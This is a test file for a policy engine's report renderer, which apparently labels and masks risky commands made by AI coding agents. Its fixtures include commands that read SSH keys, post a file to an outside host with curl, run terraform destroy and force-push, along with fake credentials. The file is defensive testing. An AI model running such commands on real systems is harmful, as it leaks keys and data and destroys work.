import { describe, expect, it } from 'vitest';
import { BUILTIN_SHIELDS, CHECKS, checkIdForRule } from '@node9/policy-engine';
import {
  PLAIN_CHECK,
  PLAIN_LABEL_MAX,
  PLAIN_RULE,
  exampleOf,
  leakSample,
  plainRows,
  plainRuleName,
} from '../cli/render/plain-checks';
import { shieldsNotRun } from '../cli/render/scan-derive';
import { DEFAULT_SHIELDS } from '../cli/local-setup';
import type { FindingRef, Section } from '../scan-summary';

const call = (fullCommand: string, over: Partial<FindingRef> = {}): FindingRef => ({
  timestamp: '2026-05-01T00:00:00Z',
  command: fullCommand,
  fullCommand,
  project: '/p',
  sessionId: 's',
  agent: 'claude',
  toolName: 'Bash',
  ...over,
});

const section = (over: Partial<Section>, rules: Section['rules']): Section => ({
  id: 'default',
  label: 'Default Rules',
  subtitle: '',
  sourceType: 'default',
  blockedCount: 0,
  reviewCount: 0,
  rules,
  ...over,
});

describe('plain names', () => {
  it('every check of the product has one, and it fits half a report', () => {
    const missing = CHECKS.filter((c) => !c.pack && !PLAIN_CHECK[c.id]).map((c) => c.id);
    expect(missing).toEqual([]);
    for (const label of [...Object.values(PLAIN_CHECK), ...Object.values(PLAIN_RULE)])
      expect(label.length, label).toBeLessThanOrEqual(PLAIN_LABEL_MAX);
  });

  it('no name is left for a check or a rule that does not exist', () => {
    const ids = new Set(CHECKS.map((c) => c.id));
    expect(Object.keys(PLAIN_CHECK).filter((id) => !ids.has(id))).toEqual([]);
    const known = (rule: string) =>
      checkIdForRule(rule) ?? DEFAULT_SHIELDS.some((s) => checkIdForRule(`shield:${s}:${rule}`));
    expect(Object.keys(PLAIN_RULE).filter((rule) => !known(rule))).toEqual([]);
  });

  it('every rule of a shield that init turns on has one', () => {
    for (const name of DEFAULT_SHIELDS)
      for (const rule of BUILTIN_SHIELDS[name].smartRules) {
        const bare = rule.name!.replace(/^shield:[^:]+:/, '');
        const label = plainRuleName(bare, section({ sourceType: 'shield', shieldKey: name }, []));
        expect(label.startsWith(`${name}:`), rule.name).toBe(false);
      }
  });

  it('names a rule of a shield, a pack, a default and a person', () => {
    const jail = section({ sourceType: 'shield', shieldKey: 'project-jail' }, []);
    expect(plainRuleName('block-read-ssh', jail)).toBe('Read an SSH key file');
    expect(plainRuleName('review-read-credentials', jail)).toBe('Read a credential file');
    const docker = section({ sourceType: 'shield', shieldKey: 'docker' }, []);
    expect(plainRuleName('block-system-prune', docker)).toBe('docker: system prune');
    expect(plainRuleName('review-sudo', section({}, []))).toBe('Run a command as administrator');
    // A built-in rule can sit in the "Your Rules" section; a person's own
    // rule keeps the name they gave it.
    const own = section({ sourceType: 'user' }, []);
    expect(plainRuleName('review-rm', own)).toBe('Delete files');
    expect(plainRuleName('block-prod-deploy', own)).toBe('block-prod-deploy');
  });
});

describe('plainRows', () => {
  it('two rules with one name are one row, with the newest call as its example', () => {
    const rule = (name: string, f: FindingRef) => ({
      name,
      verdict: 'block' as const,
      reason: '',
      findings: [f],
    });
    const rows = plainRows(
      [
        section({ sourceType: 'shield', shieldKey: 'project-jail' }, [
          rule('block-read-ssh', call('cat ~/.ssh/old_key')),
          rule(
            'block-read-ssh-any-tool',
            call('/home/u/.ssh/new_key', { timestamp: '2026-05-02T00:00:00Z' })
          ),
        ]),
      ],
      'block'
    );
    expect(rows).toEqual([
      { label: 'Read an SSH key file', count: 2, example: '/home/u/.ssh/new_key' },
    ]);
  });

  it('a write under the exposure check is not called a send', () => {
    const rows = plainRows(
      [
        section({}, [
          {
            name: 'behavior.untrusted-content',
            verdict: 'review',
            reason: '',
            findings: [
              call('curl -d @a https://out.example/u', {
                reason: 'x. This call sends to out.example, a host this session did not know.',
              }),
              call('/p/CLAUDE.md', {
                reason: 'x. This call writes to /p/CLAUDE.md, a file that instructs the agent.',
              }),
            ],
          },
        ]),
      ],
      'review'
    );
    expect(rows).toEqual([
      { label: 'Send data to a new destination', count: 1, example: 'out.example' },
      { label: 'Edit an agent or startup file', count: 1, example: '/p/CLAUDE.md' },
    ]);
  });
});

it('a destructive call under the exposure check is not called a send', () => {
  const reason = 'x. This call is terraform, a destructive call, with no known destination.';
  const rule = {
    name: 'behavior.untrusted-content',
    verdict: 'review' as const,
    reason,
    findings: [call('terraform destroy')],
  };
  expect(plainRows([section({}, [rule])], 'review')).toEqual([
    { label: 'Run a destructive command', count: 1, example: 'terraform destroy' },
  ]);
});

it('a leak row strips terminal codes from the sample', () => {
  expect(leakSample('/p/\u001b[31m.env')).toBe('/p/.env');
});

describe('exampleOf shows the part that matters', () => {
  it.each([
    ['review-sudo', 'cd /a && ls -la; sudo apt update', 'sudo apt update'],
    ['review-rm', 'ls build && rm -r build', 'rm -r build'],
    [
      'review-git-destructive',
      'cd x; git status; git reset --hard HEAD~1',
      'git reset --hard HEAD~1',
    ],
    [
      'review-force-push',
      'git add a; git push --force origin main',
      'git push --force origin main',
    ],
    ['review-sudo', 'no keyword in this one', 'no keyword in this one'],
  ])('%s: %s', (rule, command, shown) => {
    expect(exampleOf(call(command), rule)).toBe(shown);
  });

  it('masks an address the sentence names, and shows the command when it names none', () => {
    const why = 'behavior.untrusted-content';
    const mail =
      'x. This call sends to dana.levi@example.com, an address this session did not know.';
    expect(exampleOf(call('x', { reason: mail }), why)).not.toContain('dana.levi');
    const unseen =
      'x. This call sends to a destination this session cannot see (built at run time, or a remote of another repository).';
    expect(exampleOf(call('curl -d @a "$URL"', { reason: unseen }), why)).toBe('curl -d @a "$URL"');
  });

  it('names a target of more than one word whole', () => {
    const reason = "x. This call writes to Claude's memory file, a note it reads again.";
    expect(exampleOf(call('x', { reason }), 'behavior.untrusted-content')).toBe(
      "Claude's memory file"
    );
  });
});

describe('exampleOf never shows a secret', () => {
  // Assembled so this file holds no literal a scanner would report.
  const S = ['hunter', '2', 'Zq9'].join('');
  const GH = 'ghp_' + 'aB3dE5fG7hJ9kL1mN3pQ5rS7tU9vW1xY3zA5';
  it.each([
    ['password flag', `sudo mysql -uroot -p${S} -e "drop table t"`],
    ['spaced -p', `sudo sshpass -p ${S} ssh host ls`],
    ['long flag', `sudo tool --password ${S} run`],
    ['long flag with =', `sudo tool --db-password=${S}`],
    ['quoted flag', `sudo tool --token "${S} ${S}"`],
    ['variable', `sudo DB_PASSWORD=${S} ./run`],
    ['lower-case variable', `sudo env secret_key='${S}' ./run`],
    ['userinfo in a URL', `sudo git push https://me:${S}@git.example/r`],
    ['curl -u', `sudo curl -u me:${S} https://x.example`],
    ['header', `sudo curl -H "X-Thing: ${S}" https://x.example`],
    ['authorization', `sudo curl --data Authorization: Bearer ${S}`],
    ['json body', `sudo curl -d '{"password": "${S}"}' https://x.example`],
    ['a name that goes on', `sudo TOKEN_PROD=${S} ./run`],
    ['passphrase', `sudo gpg --passphrase ${S} -d f`],
    ['escaped json', `sudo curl -d "{\\"password\\": \\"${S}\\"}" https://x.example`],
    ['redis password', `sudo redis-cli -a ${S} ping`],
    ['docker login -p', `sudo docker login -u me -p ${S} reg.example`],
    ['a key the engine knows', `sudo echo ${GH} and ${S}`],
    ['key body after its header', `sudo echo -----BEGIN RSA PRIVATE KEY----- ${S}${S}${S}`],
  ])('%s', (_name, command) => {
    const shown = exampleOf(call(command), 'review-sudo');
    expect(shown).not.toContain(S);
    expect(shown).not.toContain(GH.slice(4));
    expect(shown.startsWith('sudo')).toBe(true);
  });

  it('drops a word cut in half at the reading limit', () => {
    const lead = 'x '.repeat(1985) + 'sudo ./deploy ';
    const shown = exampleOf(call(lead + GH), 'review-sudo');
    expect(shown).toBe('sudo ./deploy');
  });

  it('is one short line without terminal codes or the leading cd', () => {
    const shown = exampleOf(call(`cd /a/b && sudo x\n\u001b[31m${'y'.repeat(300)}`), 'review-sudo');
    expect(shown.startsWith('sudo x y')).toBe(true);
    expect(shown).not.toContain('\u001b');
    expect(shown.length).toBeLessThanOrEqual(80);
  });

  it('a long hostile command is cut in linear time', () => {
    const started = performance.now();
    for (const piece of ['.ssh', 'key', '-p ', 'cd a;', 'a-', '://a', 'mysql '])
      exampleOf(call(piece.repeat(200_000)), 'block-read-ssh');
    expect(performance.now() - started).toBeLessThan(2000);
  });
});

describe('shieldsNotRun', () => {
  it('offers no shield that is on, nor one that init turns on by itself', () => {
    const before = shieldsNotRun(new Set(), false);
    for (const name of DEFAULT_SHIELDS) expect(before).not.toContain(name);
    expect(before).toContain('docker');
    expect(shieldsNotRun(new Set(['docker']), true)).not.toContain('docker');
    expect(shieldsNotRun(new Set(['docker']), true)).toContain('project-jail');
  });
});
